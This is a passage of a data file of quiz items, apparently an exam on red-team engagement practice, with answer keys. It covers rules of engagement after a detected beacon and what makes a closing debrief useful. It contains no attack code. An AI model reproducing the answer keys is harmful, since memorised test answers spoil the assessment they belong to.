        "Reply to the all-staff thread clarifying exactly which hosts you did and did not touch, to prevent panic.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The RoE is precise: pause the AFFECTED asset (WKSTN-22), preserve its state (that beacon is now evidence and the client's IR will image around it), and await written direction — while the unaffected foothold's continuation is governed by the same written direction, not by opportunism. 'Making hay while the SOC is distracted' is the exact behavior that turns detection into termination, and posting in the all-staff thread violates the confirm-or-deny clause while leaking the engagement's scope to everyone including any real intruder watching.",
      },
    },
    // ---- Q100 debrief workshop ----
    {
      idx: 100,
      type: "mcq",
      domain: "Reporting & Debrief",
      points: 10,
      prompt:
        "The client asks what the difference is between 'a good debrief' and 'reading the report aloud'. What makes the closing workshop actually valuable?",
      options: [
        "Focusing the session on the red team's most impressive tooling and techniques.",
        "Presenting the report verbatim slide by slide so everyone receives the same information.",
        "Restricting attendance to executives while engineers receive the PDF afterwards.",
        "Walking the full timeline with red and blue in the same room, mapping every detection and miss to specific telemetry, and converting each gap into an owner-agreed remediation with a date — the debrief is where gaps become engineering commitments.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "The debrief is the engagement's conversion point: raw findings become assigned work. With both colors in the room, each event on the timeline gets a verdict (detected, alerted, missed, not-logged) tied to a specific data source, and each gap leaves the room with an owner and a date. Reading slides duplicates a document; executive-only sessions orphan the engineering; and war-story sessions entertain while changing nothing — the workshop's output is commitments, not applause.",
      },
    },
  ],
};
